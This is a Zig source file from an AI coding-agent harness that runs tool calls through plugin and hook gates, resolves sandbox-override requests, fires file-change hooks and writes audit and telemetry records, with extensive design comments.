fn fireFileChangedHook(ctx: ToolExecContext, name: []const u8, args: []const u8) void {
    if (!isFileMutatingTool(name)) return;
    const file_path = arg_parse.getArg(args, "file_path") orelse
        arg_parse.getArg(args, "notebook_path") orelse
        arg_parse.getArg(args, "path") orelse return;
    // The documented detector is a filesystem watcher, explicitly "not ...
    // inspecting tool calls", so for a path `core/file_watcher.zig` actually
    // watches it owns this event outright and this path stays out of the way
    // -- firing both would run the hook twice for one `Write`, and would
    // report the tool's relative `file_path` where the watcher reports the
    // documented absolute one.
    //
    // The question is per-PATH, not "is any watcher live". Gating on the
    // latter meant one literal matcher silenced this fallback for every other
    // path in the session, and a config whose only matcher was a glob
    // (`*.zig`) silenced it while watching nothing at all -- so the event was
    // lost rather than duplicated.
    //
    // What is left here covers the paths no watcher watches, and the call
    // sites that never start one (`executeToolCall` driven directly, outside
    // a session). It cannot see a `Bash` rewrite or an outside process, which
    // is exactly why the watcher exists.
    if (file_watcher_mod.isWatchedPath(ctx.cwd, file_path)) return;
    const change_event = if (std.mem.eql(u8, name, "Write")) "add" else "change";
    var result = hooks_mod.runEvent(ctx.allocator, .{
        .event = .file_changed,
        .cwd = ctx.cwd,
        .file_path = file_path,
        .file_change_event = change_event,
        .session_id = ctx.session_id,
        .transcript_path = ctx.transcript_path,
        .prompt_id = ctx.prompt_id,
        .agent_id = ctx.agent_id,
        .mcp_ctx = @ptrCast(ctx.mcp),
        .permission_mode = effectiveApprovalMode(ctx),
    }) catch return;
    result.deinit(ctx.allocator);
}

fn runApprovedToolTrace(
    ctx: ToolExecContext,
    name: []const u8,
    args: []const u8,
    risk: types.RiskTier,
    approval_state: types.ApprovalState,
    start: i64,
    // hooks-20: when the PreToolUse hook was already run upstream (so its
    // permissionDecision could feed the approval step), the caller hands the
    // result off here so we do NOT re-run the command hook (which would fire its
    // side effects twice). When null we run the hook ourselves as before.
    pre_hook_done: ?*hooks_mod.HookRunResult,
    // hooks-permissions-09: the per-call correlator generated once by
    // `executeToolCall` (its only real caller path -- see that function's doc
    // comment) BEFORE its own PreToolUse hook fired, so Pre and Post/
    // PostFailure for the SAME call always share one id. zcode's
    // `core.parse_helpers.ToolCall` carries no id from the model response
    // (see `sdk/headless.zig`'s `ToolEvent` doc comment for the same
    // documented gap at the SDK output layer), so this is SYNTHESIZED, not
    // the model's own tool_use id.
    tool_use_id: []const u8,
    // hooks-permissions-14: a `PermissionRequest` hook's
    // `decision.updatedInput`, already flattened into the arg dialect. Null on
    // every path where no such rewrite happened. It wins over a PreToolUse
    // `updatedInput` because it is the LATER stage's rewrite: PreToolUse ran
    // before the permission decision, PermissionRequest answered it.
    arg_override: ?[]const u8,
) !ToolTrace {
    var pre_plugin = try plugins_mod.run(ctx.allocator, .{
        .event = .pre_tool_use,
        .cwd = ctx.cwd,
        .tool_name = name,
        .tool_args = args,
    });
    defer pre_plugin.deinit(ctx.allocator);

    if (pre_plugin.blocked) {
        const end = clock.nowSeconds();
        const output = if (pre_plugin.output.len > 0)
            try ctx.allocator.dupe(u8, pre_plugin.output)
        else
            try ctx.allocator.dupe(u8, "blocked by pre-tool-use plugin");
        const trace = try buildToolTrace(ctx.allocator, name, args, risk, .blocked, false, (end - start) * 1000, output);
        logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, end, 1);
        return trace;
    }

    // Reuse the upstream-run PreToolUse hook when handed off; otherwise run it
    // here. `owned_pre_hook` only holds a value when we ran it ourselves and is
    // therefore responsible for freeing it; a handed-off result is owned by the
    // caller.
    var owned_pre_hook: ?hooks_mod.HookRunResult = null;
    defer if (owned_pre_hook) |*h| h.deinit(ctx.allocator);
    const pre_hook: *hooks_mod.HookRunResult = if (pre_hook_done) |h| h else blk: {
        owned_pre_hook = try runHooksWithTrustPrompt(ctx.allocator, ctx.cwd, ctx.ask_user_fn, ctx.ask_user_ctx, .{
            .event = .pre_tool_use,
            .cwd = ctx.cwd,
            .tool_name = name,
            .tool_args = args,
            .session_id = ctx.session_id,
            .transcript_path = ctx.transcript_path,
            .prompt_id = ctx.prompt_id,
            .agent_id = ctx.agent_id,
            .mcp_ctx = @ptrCast(ctx.mcp),
            .permission_mode = effectiveApprovalMode(ctx),
            .tool_use_id = tool_use_id,
        });
        break :blk &owned_pre_hook.?;
    };

    if (pre_hook.blocked) {
        const end = clock.nowSeconds();
        const output = if (pre_hook.output.len > 0)
            try ctx.allocator.dupe(u8, pre_hook.output)
        else
            try ctx.allocator.dupe(u8, "blocked by pre-tool-use hook");
        const trace = try buildToolTrace(ctx.allocator, name, args, risk, .blocked, false, (end - start) * 1000, output);
        logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, end, 1);
        return trace;
    }

    // hooks-20: a PreToolUse hook may rewrite the tool arguments via
    // `hookSpecificOutput.updatedInput` (reference types/hooks.ts:73-76). When
    // present, the rewritten JSON replaces `args` for execution and for the
    // recorded trace -- the tool runs with what the hook produced, not what the
    // model proposed. `effective_args` borrows either the original `args` or the
    // hook-owned `updated_input` slice (both outlive this call).
    //
    // `arg_override` is the same contract one stage later -- a
    // `PermissionRequest` hook's `decision.updatedInput` -- so it wins.
    const effective_args: []const u8 = arg_override orelse
        if (pre_hook.updated_input) |ui| ui else args;

    // The authorization boundary. In `decide_only` mode every gate above has
    // run (and so has the PreToolUse hook, whose `updatedInput` is already
    // folded into `effective_args`) and the call is approved -- so return the
    // decision instead of dispatching, and let the caller execute it. The
    // parallel read-only batch is the only user: it needs the gates on the
    // main thread and the dispatch on a worker thread.
    if (ctx.decide_only) {
        const output = try ctx.allocator.dupe(u8, authorized_not_executed);
        return buildToolTrace(ctx.allocator, name, effective_args, risk, approval_state, false, 0, output);
    }

    // tools-13: a model-facing `dangerouslyDisableSandbox: true` on a bash call
    // maps to the danger-full-access profile for this single invocation, unless
    // the admin locked the sandbox key via managed settings -- then the model's
    // override is ignored and a note is recorded below.
    const sandbox_resolution = resolveBashSandboxProfile(
        name,
        effective_args,
        ctx.cfg.sandbox,
        ctx.cfg.isManagedLocked("sandbox"),
        ctx.sandbox_override_approved,
        sandbox_settings.current().allow_unsandboxed_commands,
    );

    // bench-r9 mcp-tool-advertisement: `ToolSearch` turns a tool NAME into a
    // full SCHEMA, so it has to be held to the same tool set the request was
    // built from -- otherwise a tool the operator removed, or one outside a
    // subagent's `tools:` list, is still disclosed on request. Resolved only
    // for that one tool (it reads the rule store and the environment) and
    // borrowed by `req` for the dispatch below, so it must outlive it.
    //
    // Resolved with `read_only_tools = false` on purpose: the four switches
    // this filter enforces are the operator saying the tool does not exist for
    // this session, while plan/review mode is a per-round narrowing that
    // `executeToolCall` and the loop already enforce when the call is actually
    // made. Withholding a schema there would only cost the model a round.
    var tool_visibility: ?ToolVisibility = if (isToolSearchTool(name))
        ToolVisibility.resolve(ctx.cfg, ctx.permission_rules, ctx.cwd, ctx.active_agent, false)
    else
        null;

    const req = tool_registry.ToolExecutionRequest{
        .name = name,
        .args = effective_args,
        .cwd = ctx.cwd,
        .sandbox_profile = sandbox_resolution.profile,
        .approve_high = true,
        .tool_visibility = if (tool_visibility) |*vis| vis.dispatchFilter() else null,
        // lost-work-05: the handler-level path-safety floor must honour the
        // answer `pathSafetyGate` already got. False for every direct caller
        // of `dispatch` (the parallel read-only batch, the API server), so
        // the floor still holds on those routes.
        .path_safety_approved = ctx.path_safety_approved,
        // The same question `authorizeToolBounds` answered above, so the file
        // tools hold the write itself to those directories: hooks and prompts
        // run between that check and the write, long enough to swap a
        // directory for a symlink.
        .workspace_contained = !ctx.yolo_mode and
            !sandbox_mod.isDangerProfile(ctx.cfg.sandbox) and
            sandbox_mod.workspacePathRequired(name) and
            !bareAllowRuleWidensTool(ctx, name, effective_args),
        .browser = ctx.browser,
        .shell_snapshot_path = ctx.shell_snapshot_path,
        // bench-r15: where a `ToolSearch` disclosure is recorded, and which
        // search tools a `grep`/`find` refusal may steer at.
        .disclosed_tools = ctx.disclosed_tools,
        .search_tools = ctx.search_tools,
        // The OS shell jail's write set, handed over on the SAME call that
        // gives the in-process authorizer `Bounds.extra_dirs` below, from the
        // same field. One list, both halves of the documented boundary, so a
        // `Bash` redirect into an added directory and a `Write` into it
        // cannot disagree -- and carried on the request rather than installed
        // process-wide, because a background agent's runtime runs
        // concurrently on its own thread with its own list.
        .extra_dirs = ctx.additional_directories,
        // Whether the start envelope for a `run_in_background` command may
        // promise the model one more turn with the outcome.
        .collects_background_outcome = ctx.collects_background_outcome,
        // Exported into a Bash command's subprocess as CLAUDE_CODE_SESSION_ID.
        // `ctx.session_id` is the runtime's final id (after a `--session-id`
        // override or a resume), which is the same id the result envelope
        // reports, so a script and the transcript agree on which session ran.
        .session_id = ctx.session_id,
        .web_fetch_ctx = ctx.web_fetch_ctx,
        // Phase 9 Task 11: what `StructuredOutput` validates the model's final
        // payload against. Without it the handler validated against nothing
        // and answered every payload "accepted", so the corrective message
        // the retry loop depends on never existed.
        .response_schema = ctx.response_schema,
        // Phase 9 Task 8: the Config tool mutates the runtime config through the
        // same @constCast discipline the `/config` REPL path uses. ctx.cfg is a
        // *const Config; the Config handler only writes the tiny allowlisted
        // surface (theme, model, approval_mode, output_style).
        .config_ctx = @constCast(ctx.cfg),
    };
    // The `tool_start` record, written once every gate has decided the call
    // may run and immediately before it does: a call that never finishes
    // (zcode killed or crashed while it ran) still leaves its name, argument
    // digest, risk and approval. Under `audit_fail_closed` a call whose start
    // cannot be recorded does not run.
    if (recordToolStart(ctx.audit, ctx.allocator, name, effective_args, risk, approval_state)) |refusal| {
        const trace = try buildToolTrace(ctx.allocator, name, effective_args, risk, .blocked, false, (clock.nowSeconds() - start) * 1000, refusal);
        logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, clock.nowSeconds(), 1);
        return trace;
    }

    // repl-slash-01 / sessions-memory-06: take the turn's automatic
    // checkpoint, if this is the first tool of the turn that can change files
    // on disk. Placed here -- after every gate has decided the call may run,
    // immediately before dispatch -- so a blocked or denied call does not
    // snapshot, and so the snapshot is of the tree as it was before the first
    // real mutation. Never fails the call.
    auto_checkpoint.beforeTool(ctx.allocator, name, effective_args);

    // Execution-layer gates (empty-workspace, bash_security) then dispatch,
    // run here as the tail of the single gate sequence so the whole path --
    // policy, permission rules, approval, plugins, hooks, execution gates,
    // dispatch -- reads top-to-bottom in one place and classifyTool runs
    // exactly once (upstream in executeToolCall, passed in as `risk`).
    var executed = true;
    // `tool_error` is the tool's OWN failure signal (an MCP server's
    // `isError: true`), distinct from `executed`, which says whether the
    // gates let it run at all. Both end up on the trace so a `tool_result`
    // can be marked correctly either way.
    var tool_error = false;
    // The third state the PostToolUseFailure contract needs: the tool RAN and
    // then failed. Neither `executed` (did a gate let it run?) nor
    // `tool_error` (did the tool return a protocol error result?) can say it
    // -- a command that ran and exited 1 sets `executed = true` and
    // `tool_error = false` while being the single most unambiguous instance of
    // "a tool that started executing fails". `run_exit_code` is the exit
    // status behind it, which is what the documented `Exit code N` first line
    // of the event's `error` string is built from.
    var run_failed = false;
    var run_exit_code: ?i32 = null;
    const gate_output: []u8 = if (tool_registry.applyExecutionGates(ctx.allocator, req) catch |err|
        return toolExecErrorTrace(ctx, name, effective_args, risk, approval_state, start, err, tool_use_id)) |blocked|
    blk: {
        executed = false;
        break :blk blocked;
    } else blk: {
        const outcome = tool_registry.dispatchDetailed(ctx.allocator, if (ctx.cfg.mcp_tool_bridge_enabled) ctx.mcp else null, req) catch |err|
            return toolExecErrorTrace(ctx, name, effective_args, risk, approval_state, start, err, tool_use_id);
        tool_error = outcome.is_error;
        run_failed = outcome.run_failed;
        run_exit_code = outcome.exit_code;
        break :blk outcome.text;
    };
    defer ctx.allocator.free(gate_output);
    // hooks-permissions-09: the tool's own execution time, in milliseconds
    // (reference: "Tool execution time in milliseconds"), captured right
    // after dispatch resolves and BEFORE any post-tool-use hook runs, so a
    // synchronous hook's own runtime is never counted as tool time. Same
    // second-granularity clock (`clock.nowSeconds`) `buildToolTrace`'s own
    // `duration_ms` already uses throughout this file.
    const dispatch_end = clock.nowSeconds();
    const dispatch_duration_ms: u64 = @intCast(@max(@as(i64, 0), (dispatch_end - start) * 1000));

    var post_plugin = try plugins_mod.run(ctx.allocator, .{
        .event = .post_tool_use,
        .cwd = ctx.cwd,
        .tool_name = name,
        .tool_args = effective_args,
        .tool_output = gate_output,
        .tool_success = executed,
    });
    defer post_plugin.deinit(ctx.allocator);

    // Which post-tool event this call fires, from the documented trigger:
    // "Runs when a tool that started executing fails: the tool threw an
    // error, or an MCP tool returned an error result", and for Bash "a
    // command that ran and exited produces a first line `Exit code N`".
    //
    // Three states, not two:
    //   - `executed == false`: an execution gate (empty-workspace /
    //     bash_security / ...) refused to run the tool.
    //   - `run_failed`: the tool ran and failed -- a non-zero shell exit, a
    //     timeout, an MCP `isError: true` result.
    //   - otherwise: the tool ran and succeeded, a normal PostToolUse.
    //
    // The middle state is the one that was missing: `executed` was the whole
    // decision, so the single most common tool failure a team wires an alert
    // on -- a failing command -- dispatched PostToolUse and the configured
    // PostToolUseFailure hook never saw it. A thrown Zig error from dispatch
    // is handled separately by `toolExecErrorTrace`'s own
    // `firePostToolUseFailureHook` call, since that path never reaches here.
    // `run_failed`, not `tool_error`: the dispatch layer sets `run_failed` for
    // an MCP `isError: true` result (which DID execute) and deliberately
    // leaves it false for an unknown tool name, which `is_error` also marks
    // but which never started executing -- "an unknown tool name ... fire[s]
    // neither PreToolUse nor PostToolUseFailure".
    const tool_ran_and_failed = executed and run_failed;
    const post_event: hooks_mod.HookEvent = if (!executed or tool_ran_and_failed)
        .post_tool_use_failure
    else
        .post_tool_use;

    // PostToolUseFailure's `error` field is "generally the same text Claude
    // receives as the failed tool's result", with one documented shape rule:
    // "For Bash and PowerShell, a command that ran and exited produces a
    // first line `Exit code N`, then any output the command produced". zcode
    // reports the status machine-readably further down its own output, so the
    // documented first line is prepended for the hook payload only -- the
    // model-facing tool result is untouched.
    const failure_text: ?[]u8 = if (post_event == .post_tool_use_failure and run_exit_code != null and run_exit_code.? != 0)
        std.fmt.allocPrint(ctx.allocator, "Exit code {d}\n{s}", .{ run_exit_code.?, gate_output }) catch null
    else
        null;
    defer if (failure_text) |t| ctx.allocator.free(t);
    const hook_tool_output: []const u8 = failure_text orelse gate_output;

    var post_hook = try runHooksWithTrustPrompt(ctx.allocator, ctx.cwd, ctx.ask_user_fn, ctx.ask_user_ctx, .{
        .event = post_event,
        .cwd = ctx.cwd,
        .tool_name = name,
        .tool_args = effective_args,
        .tool_output = hook_tool_output,
        .tool_success = executed and !tool_ran_and_failed,
        .session_id = ctx.session_id,
        .transcript_path = ctx.transcript_path,
        .prompt_id = ctx.prompt_id,
        .agent_id = ctx.agent_id,
        .mcp_ctx = @ptrCast(ctx.mcp),
        .permission_mode = effectiveApprovalMode(ctx),
        // hooks-permissions-09: the same per-call id PreToolUse saw (when run
        // in this function -- see the top-of-function doc comment) and the
        // tool's own execution time, captured just above before this hook ran.
        .tool_use_id = tool_use_id,
        .duration_ms = dispatch_duration_ms,
    });
    defer post_hook.deinit(ctx.allocator);

    // hooks-permissions-03: fire FileChanged for a genuinely successful
    // file-mutating call (executed, and neither hook layer blocked it) --
    // the reference's `{file_path, event: "change"|"add"|"unlink"}` (unlink
    // is unreachable here: none of these four tools delete a file).
    if (executed and !post_hook.blocked) {
        fireFileChangedHook(ctx, name, effective_args);
    }

    // Ownership handoff pattern: `output` is a heap-allocated buffer we
    // build up here (possibly rewritten by the plugin/hook post passes)
    // and then hand to buildToolTrace, which takes ownership and frees
    // it on any of its own internal errors. The local `handed_off`
    // flag gates our errdefer so it only fires BEFORE the handoff.
    // Previously the errdefer ran unconditionally, so if buildToolTrace
    // hit OOM in one of its internal dupes it would free `output`
    // (via its own errdefer) and then this errdefer would free it a
    // second time when the error propagated -- a hard double-free.
    //
    // The base is what the tool really produced -- unless a PostToolUse hook
    // asked for it to be REPLACED. "`updatedToolOutput` | Replaces the tool's
    // output with the provided value before it is sent to Claude", and
    // `updatedMCPToolOutput` does the same "for MCP tools only", which is why
    // the two carriers arrive separately and only one of them is consulted
    // for a built-in tool. `updatedToolOutput` wins when both arrive ("Prefer
    // `updatedToolOutput`, which also works for built-in tools").
    //
    // This is a replacement, not an append: the appends below (the plugin
    // note, the hook's own `additionalContext`) still ride on top, because
    // the docs contrast the two in one sentence -- `decision: "block"` "adds
    // the `reason` next to the tool result. Claude still sees the original
    // output; to replace it, use `updatedToolOutput`". A redaction hook whose
    // text were merely appended would have redacted nothing: the secret it
    // was configured to remove would still be sitting above its replacement.
    //
    // Only what the MODEL reads changes. `output` is the model-facing text
    // (which the trace carries, because the trace is what the tool_result and
    // the stream-json `tool_result` event are built from -- replacing it there
    // is the whole point of the field), while the AUDIT record keeps
    // `gate_output`, what the tool itself produced and what the hook was
    // shown. That is the documented warning: "The tool has already run by the
    // time the hook fires ... Telemetry such as OpenTelemetry tool spans and
    // analytics events also captures the original output before the hook
    // runs." A hook that could rewrite the audited record of a tool's result
    // would be a hook that launders its own tool calls, so the original is
    // carried separately on `ToolTrace.audit_output` and read by
    // `auditOutputOf`. Set only when a replacement actually arrived: with no
    // hook in play there is nothing to keep apart, and the record is
    // `output` exactly as before.
    const hook_replacement: ?[]const u8 = post_hook.updated_tool_output orelse
        (if (mcp_name.isMcpToolName(name)) post_hook.updated_mcp_tool_output else null);
    var output = try ctx.allocator.dupe(u8, hook_replacement orelse gate_output);
    var handed_off = false;
    errdefer if (!handed_off) ctx.allocator.free(output);
    const audit_output: ?[]u8 = if (hook_replacement == null)
        null
    else
        try ctx.allocator.dupe(u8, gate_output);
    errdefer if (audit_output) |a| ctx.allocator.free(a);
    if (post_plugin.output.len > 0) {
        const next = try std.fmt.allocPrint(ctx.allocator, "{s}\n\n[post-tool-use plugin]\n{s}", .{ output, post_plugin.output });
        ctx.allocator.free(output);
        output = next;
    }
    // What the post hook said rides back on the tool output, which is how the
    // documented delivery point for a PostToolUse / PostToolUseFailure
    // `additionalContext` -- "next to the tool result" -- is reached. Labelled
    // with the event that actually fired, so a failure hook's context is not
    // presented to the model as a PostToolUse note.
    if (post_hook.output.len > 0) {
        const next = try std.fmt.allocPrint(ctx.allocator, "{s}\n\n[{s} hook]\n{s}", .{
            output,
            hooks_mod.eventName(post_event),
            post_hook.output,
        });
        ctx.allocator.free(output);
        output = next;
    }
    if (sandbox_resolution.ignored_by_policy) {
        // tools-13: tell the model its full-access request was overridden by an
        // admin sandbox lock so it does not assume it ran with full access.
        const next = try std.fmt.allocPrint(ctx.allocator, "{s}\n\n[dangerouslyDisableSandbox ignored: enterprise policy locks the sandbox]", .{output});
        ctx.allocator.free(output);
        output = next;
    }
    // What the two notes below have to tell the model about how the command
    // actually ran. The OS sandbox is opt-in, so "it ran under the
    // '<profile>' sandbox profile" is only true when something switched the
    // sandbox on; saying it otherwise would send the model hunting for a
    // confinement that was never there, which is the same failure the
    // `ignored_without_approval` comment below describes in the other
    // direction. The REFUSAL is unchanged either way -- no note is what
    // decides whether the override is honoured.
    const ran_how: []const u8 = if (sandbox_mod.shellSandboxActive(ctx.cfg.sandbox))
        "the command ran under the sandbox"
    else
        "the command was not sandboxed to begin with (the sandbox is off for this session; sandbox.enabled turns it on), though the session profile's own refusals still applied";
    if (sandbox_resolution.ignored_by_strict_sandbox) {
        // `sandbox.allowUnsandboxedCommands: false`. No approval would have
        // helped, so the note says what actually would: an operator's
        // `sandbox.excludedCommands` entry is the one route left.
        const next = try std.fmt.allocPrint(ctx.allocator, "{s}\n\n[dangerouslyDisableSandbox ignored: sandbox.allowUnsandboxedCommands is false, so the parameter is ignored for this whole session -- {s}, profile '{s}'. Only a sandbox.excludedCommands entry runs a command outside the sandbox.]", .{ output, ran_how, ctx.cfg.sandbox });
        ctx.allocator.free(output);
        output = next;
    }
    if (sandbox_resolution.ignored_without_approval) {
        // The flag was set but no human approved this specific override (a
        // headless run, or `--permission-prompts none`). Say how it really
        // ran, or the model reads a permission-denied failure as "the sandbox
        // is off and the box is broken" and retries forever.
        const next = try std.fmt.allocPrint(ctx.allocator, "{s}\n\n[dangerouslyDisableSandbox ignored: running it unsandboxed needs explicit user approval, which this session cannot ask for -- {s}, profile '{s}']", .{ output, ran_how, ctx.cfg.sandbox });
        ctx.allocator.free(output);
        output = next;
    }

    const end = clock.nowSeconds();
    handed_off = true;
    var trace = try buildToolTrace(ctx.allocator, name, effective_args, risk, approval_state, executed, (end - start) * 1000, output);
    // Hand the pre-replacement text to the trace BEFORE the record is logged:
    // `logToolInvocationRecord` reads it through `auditOutputOf`, and nothing
    // between here and the return can fail, so the trace owns it from this
    // point and frees it in `deinit`.
    trace.audit_output = audit_output;
    trace.tool_error = tool_error;
    logToolInvocationRecord(ctx.allocator, ctx.audit, ctx.cloud_telemetry_opt_in, ctx.control_plane_url, ctx.control_plane_token, trace, start, end, if (trace.executed) 0 else 1);
    return trace;
}

/// Cap on the tool-argument string recorded in the audit payload. Long
/// enough for any realistic command line or edit header, short enough
/// that a pathological argument blob cannot dominate the log.
const audit_args_cap: usize = 4096;

/// Cut at the cap, but never mid-codepoint: a fixed byte boundary turns a
/// perfectly valid UTF-8 argument string into an invalid one, and
/// `std.json` serialises an invalid `[]const u8` as an array of byte
/// integers rather than a string -- which both defeats secret redaction
/// and trips the audit logger's fail-closed privacy pass.
fn truncateAuditArgs(args: []const u8) []const u8 {
    return args[0..audit_logger.utf8TruncateLen(args, audit_args_cap)];
}

/// The `args` field exactly as it goes into an audit payload: capped on a
/// codepoint boundary, then UTF-8-sanitised so the serialiser always
/// emits a JSON string and both audit redactors can see it. Caller owns
/// the result.
fn auditArgsAlloc(allocator: std.mem.Allocator, args: []const u8) ![]u8 {
    return audit_logger.sanitizeUtf8Alloc(allocator, truncateAuditArgs(args));
}

/// Hex SHA-256 of the full (untruncated) arguments, written into `buf`.
/// Unlike the Wyhash `args_hash` this is a cryptographic commitment, so
/// an auditor holding a candidate argument string can prove it is the
/// one that ran.
fn argsSha256Hex(args: []const u8, buf: *[64]u8) []const u8 {
    var digest: [32]u8 = undefined;
    std.crypto.hash.sha2.Sha256.hash(args, &digest, .{});
    const hex_digits = "0123456789abcdef";
    for (digest, 0..) |byte, idx| {
        buf[idx * 2] = hex_digits[(byte >> 4) & 0x0f];
        buf[idx * 2 + 1] = hex_digits[byte & 0x0f];
    }
    return buf[0..];
}

/// The output text the AUDIT record and the telemetry payload serialise: what
/// the tool itself produced, which is `trace.output` unless a PostToolUse
/// hook's `updatedToolOutput` replaced the model-facing text, in which case
/// `trace.audit_output` holds the original.
///
/// One accessor rather than two call sites reading the optional, so a future
/// payload builder cannot quietly log the replacement: "Telemetry such as
/// OpenTelemetry tool spans and analytics events also captures the original
/// output before the hook runs" is a property of the record, not of one
/// serialiser.
pub fn auditOutputOf(trace: ToolTrace) []const u8 {
    return trace.audit_output orelse trace.output;
}

pub fn logToolInvocationRecord(allocator: std.mem.Allocator, audit: *@import("core/logger.zig").AuditLogger, cloud_telemetry_opt_in: bool, control_plane_url: []const u8, control_plane_token: []const u8, trace: ToolTrace, start_ts: i64, end_ts: i64, exit_status: i32) void {
    // This function is best-effort: if we cannot build the payload or
    // deliver it, log a warning and return normally. Returning an error
    // here would force every caller to handle the failure and would
    // leak the `trace` struct's owned strings since the trace is
    // already fully constructed by the time we're called. syncAuditDirect
    // already swallows its own errors, so this matches the existing
    // contract for telemetry delivery failures.

    // Count this tool execution exactly once (this function is the single
    // chokepoint every tool-call path funnels through, and it is not on the
    // retry path). Label by tool name so /otel can break the total down per
    // tool. Falls back to the unlabeled counter if the labeled name cannot
    // be built (OOM) so the aggregate total is never lost.
    {
        const m = metrics.globalMetrics();
        if (metrics.labeledName(allocator, metrics.Names.tool_executions_total, &.{.{ "tool", trace.name }})) |labeled| {
            defer allocator.free(labeled);
            m.increment(labeled);
        } else |_| {
            m.increment(metrics.Names.tool_executions_total);
        }
    }

    const record = types.ToolInvocationRecord{
        .tool_name = trace.name,
        .args_hash = std.hash.Wyhash.hash(0, trace.args),
        .risk_tier = trace.risk,
        .approval_state = trace.approval_state,
        .start_ts = start_ts,
        .end_ts = end_ts,
        .exit_status = exit_status,
    };

    // analytics-10: when per-attribute telemetry controls are configured, the
    // string-valued attributes of the record are routed through the allowlist /
    // cardinality filter and the payload is rebuilt from only the surviving
    // attributes. When nothing is configured (the default) the fast fixed-shape
    // path below runs unchanged.
    if (telemetry_attributes.active()) {
        var filtered_digest_buf: [64]u8 = undefined;
        const filtered_call_id = audit.endToolCall(trace.name, argsSha256Hex(trace.args, &filtered_digest_buf));
        if (buildFilteredToolInvocationPayload(allocator, record, trace, filtered_call_id)) |payload| {
            defer allocator.free(payload);
            syncAuditDirect(audit, cloud_telemetry_opt_in, allocator, control_plane_url, control_plane_token, "tool_invocation", payload) catch {};
        } else |_| {
            std.log.warn("audit: failed to build filtered tool_invocation payload (OOM)", .{});
        }
        return;
    }

    var args_digest_buf: [64]u8 = undefined;
    const args_digest = argsSha256Hex(trace.args, &args_digest_buf);
    // The `call_id` of this call's `tool_start`; null for a call that was
    // refused before it could start.
    const call_id = audit.endToolCall(trace.name, args_digest);
    const raw_output = auditOutputOf(trace);
    const output_digest = audit_logger.sha256Hex(raw_output);
    // With bodies redacted (the default) the logger blanks `args` and
    // `output` anyway; do not build what nobody will see. The digests and
    // lengths below are what such a record carries instead.
    const bodies = !audit.redactsPromptBodies();
    const audit_args = (if (bodies) auditArgsAlloc(allocator, trace.args) else allocator.dupe(u8, "")) catch {
        std.log.warn("audit: failed to build tool_invocation payload (OOM)", .{});
        return;
    };
    defer allocator.free(audit_args);
    const audit_output = (if (bodies) audit_logger.sanitizeUtf8Alloc(allocator, raw_output) else allocator.dupe(u8, "")) catch {
        std.log.warn("audit: failed to build tool_invocation payload (OOM)", .{});
        return;
    };
    defer allocator.free(audit_output);
    const payload = std.fmt.allocPrint(
        allocator,
        "{f}",
        .{std.json.fmt(.{
            .call_id = call_id,
            .tool_name = record.tool_name,
            .args_hash = record.args_hash,
            // The arguments themselves: "which shell command ran, which
            // file was written" is the first question asked after an
            // incident, and a 64-bit Wyhash of them answers none of it.
            // Capped, secret-redacted by the audit logger, and blanked
            // under privacy_redact_prompt_bodies (the `args` key is on
            // the redactor's list).
            .args = audit_args,
            .args_truncated = trace.args.len > audit_args_cap,
            .args_chars = trace.args.len,
            // SHA-256 over the full arguments, so the digest is a real
            // commitment an auditor can check a candidate string
            // against; args_hash stays for existing consumers.
            .args_sha256 = args_digest,
            .risk_tier = types.riskTierToString(record.risk_tier),
            // Who authorised it: a person, a rule, a hook, a flag, or a
            // bypass -- never "user_approved" for a call nobody saw.
            .approval_state = approvalStateToString(record.approval_state),
            .approval_reason = approvalReasonOf(record.approval_state),
            .start_ts = record.start_ts,
            .end_ts = record.end_ts,
            .exit_status = record.exit_status,
            .output = audit_output,
            .output_chars = raw_output.len,
            .output_sha256 = output_digest,
        }, .{})},
    ) catch {
        std.log.warn("audit: failed to build tool_invocation payload (OOM)", .{});
        return;
    };
    defer allocator.free(payload);

    syncAuditDirect(audit, cloud_telemetry_opt_in, allocator, control_plane_url, control_plane_token, "tool_invocation", payload) catch {};
}

/// "Always allow" answered at a prompt: persist the derived allow rule (for
/// the tools whose grants outlive the session) and record that the rule set
/// changed. The four prompt paths that offer "always" all come through here.
fn recordPermissionGrant(ctx: ToolExecContext, name: []const u8, args: []const u8) void {
    permission_grant_store.record(ctx.allocator, ctx.cwd, name, args);
    const persisted = permission_grant_store.persistsAcrossSessions(name);
    const payload = std.fmt.allocPrint(ctx.allocator, "{f}", .{std.json.fmt(.{
        .tool_name = name,
        .scope = if (persisted) "local_settings" else "session",
        .file = if (persisted) ".claude/settings.local.json" else "",
        .cwd = ctx.cwd,
    }, .{})}) catch return;
    defer ctx.allocator.free(payload);
    ctx.audit.log("permission_grant", payload) catch {};
}

/// Write the `tool_start` record for a call about to run, minting the
/// `call_id` its `tool_invocation` repeats. Returns the refusal text (owned)
/// when the record cannot be written and `audit_fail_closed = true`; null
/// otherwise (the logger has warned). The parallel read-only batch calls it
/// too, so every path that runs a tool records the start.
pub fn recordToolStart(audit: *audit_logger.AuditLogger, allocator: std.mem.Allocator, name: []const u8, args: []const u8, risk: types.RiskTier, approval_state: types.ApprovalState) ?[]u8 {
    var digest_buf: [64]u8 = undefined;
    const digest = argsSha256Hex(args, &digest_buf);
    const call_id = audit.beginToolCall(name, digest);
    const payload = std.fmt.allocPrint(allocator, "{f}", .{std.json.fmt(.{
        .call_id = call_id,
        .tool_name = name,
        .args_sha256 = digest,
        .args_chars = args.len,
        .risk_tier = types.riskTierToString(risk),
        .approval_state = approvalStateToString(approval_state),
        .approval_reason = approvalReasonOf(approval_state),
        .start_ts = clock.nowSeconds(),
    }, .{})}) catch return null;
    defer allocator.free(payload);
    return audit.toolStartRefusal(allocator, name, payload);
}

/// Build a tool_invocation JSON payload after routing the record's string-valued
/// attributes through the active per-attribute telemetry controls (allowlist +
/// cardinality). Only consulted when telemetry_attributes.active() is true. The
/// numeric fields (args_hash / timestamps / exit_status) and the output body are
/// not subject to the per-attribute key allowlist (they are not cardinality
/// risks the reference targets); only the low-cardinality string labels
/// (tool_name, risk_tier, approval_state) are filterable. Caller owns the result.
fn buildFilteredToolInvocationPayload(allocator: std.mem.Allocator, record: types.ToolInvocationRecord, trace: ToolTrace, call_id: ?[16]u8) ![]u8 {
    const attrs = [_]telemetry_attributes.Attribute{
        .{ .key = "tool_name", .value = record.tool_name },
